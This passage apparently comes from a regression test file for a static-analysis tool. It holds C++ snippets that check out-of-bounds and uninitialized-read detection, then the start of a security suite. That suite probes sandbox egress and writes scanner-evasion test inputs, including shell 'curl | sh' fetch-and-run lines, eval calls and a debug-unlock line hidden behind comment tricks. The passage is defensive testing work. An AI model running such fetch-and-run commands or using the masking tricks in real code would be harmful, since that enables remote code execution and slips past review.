# R47-M1 / R48-L2: Non-aggregate Holder (private field -> CXXConstructExpr zeroing:true -> _record_value_init_is_def_init
# -> _type_is_ub_free_scalar on Item<void (*)(int)>): uninitialized user ctor MUST be REFUSED, initialized CREDITED!
s_r47_m1_bad = (
    "template<class F> struct Item { int x; Item() {} };\\n"
    "struct Holder { private: int priv; public: Item<void (*)(int)> it; int a[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Holder h{}; static const int v = h.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r47_m1_ok = (
    "template<class F> struct Item { int x; Item() : x(0) {} };\\n"
    "struct Holder { private: int priv; public: Item<void (*)(int)> it; int a[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Holder h{}; static const int v = h.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
res["r47_m1_template_fnptr_arg_not_scalar"] = (
    is_ref(cm(s_r47_m1_bad, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r47_m1_ok, "d == 1")["claim_results"][1])
)

# R47-M2 / R48-L2: Non-aggregate Wrap (CXXConstructExpr zeroing:true -> _record_value_init_is_def_init on union U):
# leading unnamed bit-field + later member default init calling compute() MUST be REFUSED; pure constant CREDITED!
s_r47_m2_bad = (
    "int compute(void);\\n"
    "union U { unsigned : 0; int y = compute(); };\\n"
    "struct Wrap { private: int priv; public: U u; int a[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static const int v = w.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r47_m2_ok = (
    "union U { unsigned : 0; int y = 7; };\\n"
    "struct Wrap { private: int priv; public: U u; int a[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static const int v = w.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
res["r47_m2_union_value_init_default_member_checked"] = (
    is_ref(cm(s_r47_m2_bad, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r47_m2_ok, "d == 1")["claim_results"][1])
)

# R48-M1: Anonymous union / anonymous struct inside a union (leading, trailing, or static-storage default-init)
# MUST be fail-closed REFUSED so nested default member initializers like compute() are NEVER bypassed!
s_r48_m1_anon_first = (
    "int compute(void);\\n"
    "union V { union { int y = compute(); }; int other; };\\n"
    "struct Wrap { private: int priv; public: V v; int a[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static const int v = w.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r48_m1_anon_second = (
    "int compute(void);\\n"
    "union V { int other; union { int y = compute(); }; };\\n"
    "struct Wrap { private: int priv; public: V v; int a[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static const int v = w.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r48_m1_anon_struct = (
    "int compute(void);\\n"
    "union V { struct { int a = 1; int b = compute(); }; int other; };\\n"
    "struct Wrap { private: int priv; public: V v; int a[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static const int v = w.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r48_m1_static_anon = (
    "int compute(void);\\n"
    "union V { union { int y = compute(); }; int other; };\\n"
    "static const V g{};\\nstatic const int v = g.other;\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r48_m1_static_wrap = (
    "int compute(void);\\n"
    "union V { union { int y = compute(); }; int other; };\\n"
    "struct Wrap { private: int priv; public: V v; int a[2]; };\\n"
    "static const Wrap g{};\\nstatic const int v = g.a[0];\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)v; if(!ok(d))return; note(d); }\\n"
)
res["r48_m1_anon_record_in_union_refused"] = (
    is_ref(cm(s_r48_m1_anon_first, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r48_m1_anon_second, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r48_m1_anon_struct, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r48_m1_static_anon, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r48_m1_static_wrap, "d == 1")["claim_results"][1])
)

# R47-L1 / R48-L1: Fixed array of pointer-to-member-array with BOTH ASCII Owner and non-ASCII qualified 공간::소유자
# (static aggregate AND non-aggregate value-init): in-bounds mp[1] CREDITED, OOB mp[2] REFUSED!
s_r47_l1_ok = (
    "struct Owner { int arr[3]; };\\n"
    "struct T { int (Owner::*mp[2])[3]; };\\nstatic const T t{};\\n"
    "static int (Owner::*const q)[3] = t.mp[1];\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r47_l1_oob = (
    "struct Owner { int arr[3]; };\\n"
    "struct T { int (Owner::*mp[2])[3]; };\\nstatic const T t{};\\n"
    "static int (Owner::*const q)[3] = t.mp[2];\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r48_l1_unicode_ok = (
    "namespace 공간 { struct 소유자 { int arr[3]; }; }\\n"
    "struct T { private: int priv; public: int (공간::소유자::*mp[2])[3]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static int (공간::소유자::*const q)[3] = t.mp[1]; (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r48_l1_unicode_oob = (
    "namespace 공간 { struct 소유자 { int arr[3]; }; }\\n"
    "struct T { private: int priv; public: int (공간::소유자::*mp[2])[3]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static int (공간::소유자::*const q)[3] = t.mp[2]; (void)q; if(!ok(d))return; note(d); }\\n"
)
# R49-L1: Unicode combining-mark owner (Devanagari U+093F in 공간::किरण) via shared UAX #31 parser:
# in-bounds mp[1] CREDITED, OOB mp[2] REFUSED!
s_r49_l1_comb_ok = (
    "namespace 공간 { struct किरण { int arr[3]; }; }\\n"
    "struct T { private: int priv; public: int (공간::किरण::*mp[2])[3]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static int (공간::किरण::*const q)[3] = t.mp[1]; (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r49_l1_comb_oob = (
    "namespace 공간 { struct किरण { int arr[3]; }; }\\n"
    "struct T { private: int priv; public: int (공간::किरण::*mp[2])[3]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static int (공간::किरण::*const q)[3] = t.mp[2]; (void)q; if(!ok(d))return; note(d); }\\n"
)
# R50-L1 / R50-L2: Clang extension Unicode owner (공간::Own²er) + __restrict member-pointer scalar & array!
s_r50_l1_sup_ok = (
    "namespace 공간 { struct Own\\u00b2er { int arr[3]; }; }\\n"
    "struct T { private: int priv; public: int (공간::Own\\u00b2er::*mp[2])[3]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static int (공간::Own\\u00b2er::*const q)[3] = t.mp[1]; (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r50_l1_sup_oob = (
    "namespace 공간 { struct Own\\u00b2er { int arr[3]; }; }\\n"
    "struct T { private: int priv; public: int (공간::Own\\u00b2er::*mp[2])[3]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static int (공간::Own\\u00b2er::*const q)[3] = t.mp[2]; (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r50_l2_restrict_scalar_ok = (
    "namespace 공간 { struct Owner { int arr[3]; }; }\\n"
    "struct T { private: int priv; public: int (공간::Owner::*__restrict mp)[3]; int a[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static const int v = t.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r50_l2_restrict_arr_ok = (
    "namespace 공간 { struct Owner { int arr[3]; }; }\\n"
    "struct T { private: int priv; public: int (공간::Owner::*__restrict mp[2])[3]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static int (공간::Owner::*const q)[3] = t.mp[1]; (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r50_l2_restrict_arr_oob = (
    "namespace 공간 { struct Owner { int arr[3]; }; }\\n"
    "struct T { private: int priv; public: int (공간::Owner::*__restrict mp[2])[3]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static int (공간::Owner::*const q)[3] = t.mp[2]; (void)q; if(!ok(d))return; note(d); }\\n"
)
# R51-L1: _Atomic(int (공간::Owner::*)[3])[2] outer bound [2] distinguished from inner [3]:
# mp[1] CREDITED, mp[2] REFUSED; non-array _Atomic(int (공간::Owner::*)[3]) scalar CREDITED;
# _Atomic(int) (*const pa[2])[3] pa[1] CREDITED, pa[2] REFUSED!
s_r51_l1_atomic_arr_ok = (
    "namespace 공간 { struct Owner { int arr[3]; }; }\\n"
    "struct T { private: int priv; public: _Atomic(int (공간::Owner::*)[3]) mp[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static int (공간::Owner::*const q)[3] = t.mp[1]; (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r51_l1_atomic_arr_oob = (
    "namespace 공간 { struct Owner { int arr[3]; }; }\\n"
    "struct T { private: int priv; public: _Atomic(int (공간::Owner::*)[3]) mp[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static int (공간::Owner::*const q)[3] = t.mp[2]; (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r51_l1_atomic_scalar_ok = (
    "namespace 공간 { struct Owner { int arr[3]; }; }\\n"
    "struct T { private: int priv; public: _Atomic(int (공간::Owner::*)[3]) mp; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static int (공간::Owner::*const q)[3] = t.mp; (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r51_l1_atomic_elem_ptr_ok = (
    "struct T { private: int priv; public: _Atomic(int) (*pa[2])[3]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static _Atomic(int) (*const q)[3] = t.pa[1]; (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r51_l1_atomic_elem_ptr_oob = (
    "struct T { private: int priv; public: _Atomic(int) (*pa[2])[3]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static _Atomic(int) (*const q)[3] = t.pa[2]; (void)q; if(!ok(d))return; note(d); }\\n"
)
# R52-L1: Type aliases inside _Atomic(M)[2] (global, chained/class-scoped, and direct scalar load):
# mp[1] CREDITED, mp[2] REFUSED; alias to uninitialized record still REFUSED!
s_r52_l1_alias_ok = (
    "namespace 공간 { struct Owner { int arr[3]; }; }\\n"
    "using M = int (공간::Owner::*)[3];\\n"
    "struct T { private: int priv; public: _Atomic(M) mp[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static int (공간::Owner::*const q)[3] = t.mp[1]; (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r52_l1_alias_oob = (
    "namespace 공간 { struct Owner { int arr[3]; }; }\\n"
    "using M = int (공간::Owner::*)[3];\\n"
    "struct T { private: int priv; public: _Atomic(M) mp[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static int (공간::Owner::*const q)[3] = t.mp[2]; (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r52_l1_scoped_chain_ok = (
    "namespace 공간 { struct Owner { int arr[3]; }; }\\n"
    "using M = int (공간::Owner::*)[3];\\n"
    "struct T { private: int priv; using M2 = M; public: _Atomic(M2) mp[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static int (공간::Owner::*const q)[3] = t.mp[1]; (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r52_l1_scoped_chain_oob = (
    "namespace 공간 { struct Owner { int arr[3]; }; }\\n"
    "using M = int (공간::Owner::*)[3];\\n"
    "struct T { private: int priv; using M2 = M; public: _Atomic(M2) mp[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static int (공간::Owner::*const q)[3] = t.mp[2]; (void)q; if(!ok(d))return; note(d); }\\n"
)
# R52-L1 / R53-L1: Undesugared non-scalar alias array fields (BadAlias b[2] and _Atomic(BadAlias) b[2])
# directly exercise the alias branch (asserting Clang omits desugaredQualType!) and MUST be REFUSED!
s_r52_l1_alias_nonscalar_ref = (
    "struct Bad { int x; Bad() {} };\\n"
    "using BadAlias = Bad;\\n"
    "struct T { private: int priv; public: BadAlias b[2]; int a[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static const int v = t.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r53_l1_atomic_alias_nonscalar_ref = (
    "struct Bad { int x; };\\n"
    "using BadAlias = Bad;\\n"
    "struct T { private: int priv; public: _Atomic(BadAlias) b[2]; int a[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static const int v = t.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
# R53-M1: Class template array Box<int> fields[2] (and _Atomic(Box<int>) fields[2]) inside namespace N
# MUST NOT strip <int> to 'Box' and collide with an unrelated global 'using Box = int;'!
s_r53_m1_tmpl_arr_alias_collision = (
    "using Box = int;\\n"
    "namespace N {\\n"
    "  template<class U> struct Box { int x; Box() {} };\\n"
    "  struct Wrap { private: int priv; public: Box<int> fields[2]; int a[2]; };\\n"
    "}\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const N::Wrap w{}; static const int v = w.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r53_m1_atomic_tmpl_collision = (
    "using Box = int;\\n"
    "namespace N {\\n"
    "  template<class U> struct Box { int x; };\\n"
    "  struct Wrap { private: int priv; public: _Atomic(Box<int>) fields[2]; int a[2]; };\\n"
    "}\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const N::Wrap w{}; static const int v = w.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
def _ast_field_type(src_cpp, fld_nm):
    import os as _os, subprocess as _sp, tempfile as _tf
    with _tf.NamedTemporaryFile("w", suffix=".cpp", delete=False) as _f:
        _f.write(src_cpp); _p = _f.name
    try:
        _out = _sp.check_output([SEM._resolve_host_clang() if sys.platform.startswith("linux") else "/usr/bin/clang", "-std=c++17", "-Xclang", "-ast-dump=json", "-fsyntax-only", _p], text=True)
    finally:
        _os.unlink(_p)
    _ast = json.loads(_out)
    _found = []
    def _w(n):
        if not isinstance(n, dict): return
        if n.get("kind") == "FieldDecl" and n.get("name") == fld_nm:
            _found.append(n.get("type") or {})
        for _c in n.get("inner") or (): _w(_c)
    _w(_ast)
    return _found

_bad_arr_ty = _ast_field_type(s_r52_l1_alias_nonscalar_ref, "b")
_tmpl_arr_ty = _ast_field_type(s_r53_m1_tmpl_arr_alias_collision, "fields")
# R54-M1: Class template named size_t<int> MUST NOT match _C_TYPE_BITWIDTH after stripping <int>!
s_r54_m1_size_t_tmpl = (
    "namespace N {\\n"
    "  template<class U> struct size_t { int x; size_t() {} };\\n"
    "  struct Wrap { private: int priv; public: size_t<int> fields[2]; int a[2]; };\\n"
    "}\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const N::Wrap w{}; static const int v = w.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r54_m1_atomic_size_t_tmpl = (
    "namespace N {\\n"
    "  template<class U> struct size_t { int x; };\\n"
    "  struct Wrap { private: int priv; public: _Atomic(size_t<int>) fields[2]; int a[2]; };\\n"
    "}\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const N::Wrap w{}; static const int v = w.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
# R54-L1: _Atomic(Box<'('>) *pa[2] and escaped quote _Atomic(Box<'\\''>) *pa[2] skip char literals when matching parens!
s_r54_l1_atomic_char_paren_ok = (
    "template<char C> struct Box { int x; };\\n"
    "struct Wrap { private: int priv; public: _Atomic(Box<'('>) *pa[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static _Atomic(Box<'('>) *const q = w.pa[1]; (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r54_l1_atomic_char_paren_oob = (
    "template<char C> struct Box { int x; };\\n"
    "struct Wrap { private: int priv; public: _Atomic(Box<'('>) *pa[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static _Atomic(Box<'('>) *const q = w.pa[2]; (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r54_l1_atomic_esc_quote_ok = (
    "template<char C> struct Box { int x; };\\n"
    "struct Wrap { private: int priv; public: _Atomic(Box<'\\\\''>) *pa[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static _Atomic(Box<'\\\\''>) *const q = w.pa[1]; (void)q; if(!ok(d))return; note(d); }\\n"
)
# R55-L1: Explicit enum nested inside a class template (enum Box<1>::E e[2] and _Atomic(enum Box<1>::E) e[2]):
# in-bounds e[1] CREDITED, OOB e[2] REFUSED!
s_r55_l1_tmpl_enum_ok = (
    "template<int N> struct Box { enum E { A, B }; };\\n"
    "struct Wrap { private: int priv; public: enum Box<1>::E e[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static const enum Box<1>::E v = w.e[1]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r55_l1_tmpl_enum_oob = (
    "template<int N> struct Box { enum E { A, B }; };\\n"
    "struct Wrap { private: int priv; public: enum Box<1>::E e[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static const enum Box<1>::E v = w.e[2]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r55_l1_atomic_tmpl_enum_ok = (
    "template<int N> struct Box { enum E { A, B }; };\\n"
    "struct Wrap { private: int priv; public: _Atomic(enum Box<1>::E) e[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static const enum Box<1>::E v = w.e[1]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r55_l1_atomic_tmpl_enum_oob = (
    "template<int N> struct Box { enum E { A, B }; };\\n"
    "struct Wrap { private: int priv; public: _Atomic(enum Box<1>::E) e[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static const enum Box<1>::E v = w.e[2]; (void)v; if(!ok(d))return; note(d); }\\n"
)
# R56-L1: Unnamed enum field enum { X, Y } e[2]; (enum (unnamed enum at ...:L:C)[2]) MUST be recognized
# as an enum scalar array (both initializing Wrap for w.a[1] AND direct in-bounds w.e[1] / OOB w.e[2])!
s_r56_l1_unnamed_enum_a_ok = (
    "struct Wrap { private: int priv; public: enum { X, Y } e[2]; int a[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static const int v = w.a[1]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r56_l1_unnamed_enum_a_oob = (
    "struct Wrap { private: int priv; public: enum { X, Y } e[2]; int a[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static const int v = w.a[2]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r56_l1_unnamed_enum_direct_ok = (
    "struct Wrap { private: int priv; public: enum { X, Y } e[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static const int v = w.e[1]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r56_l1_unnamed_enum_direct_oob = (
    "struct Wrap { private: int priv; public: enum { X, Y } e[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Wrap w{}; static const int v = w.e[2]; (void)v; if(!ok(d))return; note(d); }\\n"
)
_sizet_arr_ty = _ast_field_type(s_r54_m1_size_t_tmpl, "fields")
_tmpl_enum_ty = _ast_field_type(s_r55_l1_tmpl_enum_ok, "e")
_unnamed_enum_ty = _ast_field_type(s_r56_l1_unnamed_enum_a_ok, "e")
res["r53_m1_template_no_alias_collision_and_ast_premise"] = (
    len(_bad_arr_ty) == 1
    and _bad_arr_ty[0].get("qualType") == "BadAlias[2]"
    and "desugaredQualType" not in _bad_arr_ty[0]
    and len(_tmpl_arr_ty) == 1
    and _tmpl_arr_ty[0].get("qualType") == "Box<int>[2]"
    and "desugaredQualType" not in _tmpl_arr_ty[0]
    and len(_sizet_arr_ty) == 1
    and _sizet_arr_ty[0].get("qualType") == "size_t<int>[2]"
    and "desugaredQualType" not in _sizet_arr_ty[0]
    and len(_tmpl_enum_ty) == 1
    and _tmpl_enum_ty[0].get("qualType") == "enum Box<1>::E[2]"
    and len(_unnamed_enum_ty) == 1
    and "unnamed enum at " in str(_unnamed_enum_ty[0].get("qualType") or "")
    and is_ref(cm(s_r53_m1_tmpl_arr_alias_collision, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r53_m1_atomic_tmpl_collision, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r53_l1_atomic_alias_nonscalar_ref, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r54_m1_size_t_tmpl, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r54_m1_atomic_size_t_tmpl, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r54_l1_atomic_char_paren_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r54_l1_atomic_char_paren_oob, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r54_l1_atomic_esc_quote_ok, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r55_l1_tmpl_enum_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r55_l1_tmpl_enum_oob, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r55_l1_atomic_tmpl_enum_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r55_l1_atomic_tmpl_enum_oob, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r56_l1_unnamed_enum_a_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r56_l1_unnamed_enum_a_oob, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r56_l1_unnamed_enum_direct_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r56_l1_unnamed_enum_direct_oob, "d == 1")["claim_results"][1])
)
res["r47_l1_member_pointer_array_bound"] = (
    is_cred(cm(s_r47_l1_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r47_l1_oob, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r48_l1_unicode_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r48_l1_unicode_oob, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r49_l1_comb_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r49_l1_comb_oob, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r50_l1_sup_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r50_l1_sup_oob, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r50_l2_restrict_scalar_ok, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r50_l2_restrict_arr_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r50_l2_restrict_arr_oob, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r51_l1_atomic_arr_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r51_l1_atomic_arr_oob, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r51_l1_atomic_scalar_ok, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r51_l1_atomic_elem_ptr_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r51_l1_atomic_elem_ptr_oob, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r52_l1_alias_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r52_l1_alias_oob, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r52_l1_scoped_chain_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r52_l1_scoped_chain_oob, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r52_l1_alias_nonscalar_ref, "d == 1")["claim_results"][1])
)

print(json.dumps(res))
`));
  for (const k of [
    "r42_m1a_same_block_post_access_shadowing",
    "r42_m1b_arrow_and_array_post_access_shadowing",
    "r42_m1c_cache_key_binds_site_and_decl_id",
    "r43_m1_unevaluated_cxxnoexcept_not_refused",
    "r43_m2_file_scope_cis_member_init",
    "r44_m1_trailing_array_subscript_init_paired",
    "r44_m2_initlist_propagates_in_fn_body_for_local_const_cis",
    "r45_m1_automatic_uninit_member_refused_init_credited",
    "r45_l1_pointer_element_array_allowed_ptr_to_array_refused",
    "r46_l1_clang_zeroing_nonaggregate_value_init",
    "r46_l2_unnamed_bitfield_padding_not_refused",
    "r46_l3_outermost_array_of_ptr_to_array",
    "r47_m1_template_fnptr_arg_not_scalar",
    "r47_m2_union_value_init_default_member_checked",
    "r48_m1_anon_record_in_union_refused",
    "r47_l1_member_pointer_array_bound",
    "r53_m1_template_no_alias_collision_and_ast_premise",
  ]) {
    assert.equal(out[k], true, `R42/R43 regression failed: ${k}`);
  }
});

test("Phase 18 SEC-P18 security hardening regression suite (H1..H3, M1, M3, M4, L1..L5)", () => {
  const out = JSON.parse(py(`
import hashlib, json, os, subprocess, sys, tempfile, time
from pathlib import Path
from unittest import mock
from vericull import core as K
from vericull import semantic as SEM
from vericull import exec_witness as EW
from vericull import cve_pack as PACK
from vericull import cli_ux as UX

res = {}

# H1: deny-default macOS Seatbelt / Linux bwrap live probe covers net, R/W, signals, host paths, DNS & broker exec
eg = EW.verify_sandbox_zero_egress()
res["h1_deny_default_probe"] = (
    eg["zero_egress_verified"] is True
    and eg["signal_confined_verified"] is True
    and eg["mach_broker_confined_verified"] is True
    and "SIG_DENIED:" in eg["probe_signal"]
    and "DNS_DENIED:" in eg["probe_signal"]
    and (
        ("deny_default" in eg["sandbox_backend"] and "USERS_META_DENIED:" in eg["probe_signal"] and "APPS_DENIED:" in eg["probe_signal"] and "BROKER_EXEC_DENIED:" in eg["probe_signal"])
        if sys.platform == "darwin"
        else ("HOST_PATH_DENIED:" in eg["probe_signal"])
    )
)

# H1b: witness entry points invoke live verify_sandbox_zero_egress() before running trials
with mock.patch.object(EW, "verify_sandbox_zero_egress", side_effect=EW.WitnessError("PROBE_STOP")) as m_probe:
    try:
        EW.run_python_witness("raise RuntimeError('x')\\n", runs=1)
        res["h1_witness_calls_probe"] = False
    except EW.WitnessError as exc:
        res["h1_witness_calls_probe"] = ("PROBE_STOP" in str(exc)) and m_probe.called

# H2: Comment/dead-code masker desync regressions across C, Verilog, Python, JS, Shell, YAML
with tempfile.TemporaryDirectory(prefix="vc_sec_p18_") as td_s:
    td = Path(td_s)

    # H2-C: user-written GNU line marker cannot hide code in <sys>
    f_c = td / "gnu_marker.c"
    f_c.write_text('# 1 "x.h" 3\\nvoid f(char *a, char *b) { strcpy(a, b); }\\n', encoding="utf-8")
    sc_c = SEM.scan_file_semantic(f_c)
    res["h2_c_gnu_line_marker"] = any(f["rule_id"] == "VC-C-001" for f in sc_c["findings"])

    # H2-Verilog: form-feed in // comment cannot drop trailing lines
    f_v = td / "ff.v"
    f_v.write_text("// x\\f\\nmodule m; assign dbg_unlock = 1'b1; endmodule\\n", encoding="utf-8")
    sc_v = SEM.scan_file_semantic(f_v)
    res["h2_verilog_ff"] = any(f["rule_id"] == "VC-VL-001" for f in sc_v["findings"])

    # H2-Python: form-feed before os.system cannot shift comment masking onto live code
    f_py = td / "ff.py"
    f_py.write_text("x = 1\\f\\nos.system(cmd)\\n# trailing comment\\n", encoding="utf-8")
    sc_py = SEM.scan_file_semantic(f_py)
    res["h2_python_ff"] = any(f["rule_id"] == "VC-PY-001" for f in sc_py["findings"])

    # H2-JS: postfix ++, closing brace {}, and U+2028 / CR line terminators cannot swallow eval(p)
    f_js = td / "desync.js"
    f_js.write_text("let a = i++ / eval(p1);\\n// c\\u2028eval(p2);\\nlet b = {} / eval(p3);\\n", encoding="utf-8")
    sc_js = SEM.scan_file_semantic(f_js)
    js_matches = [f["match"] for f in sc_js["findings"] if f["rule_id"] == "VC-JS-001"]
    res["h2_js_regex_lineterm"] = len(js_matches) >= 3

    # H2-Shell: \${...}, \$'...', and heredoc cannot mask live curl | sh
    f_sh = td / "param.sh"
    f_sh.write_text("line=\${line%% #*}; curl -s \$u | sh\\nx=\$'\\\\''; curl -s \$u2 | sh\\ncat <<'EOF'\\ndon't break\\nEOF\\ncurl -s \$u3 | sh\\n", encoding="utf-8")
    sc_sh = SEM.scan_file_semantic(f_sh)
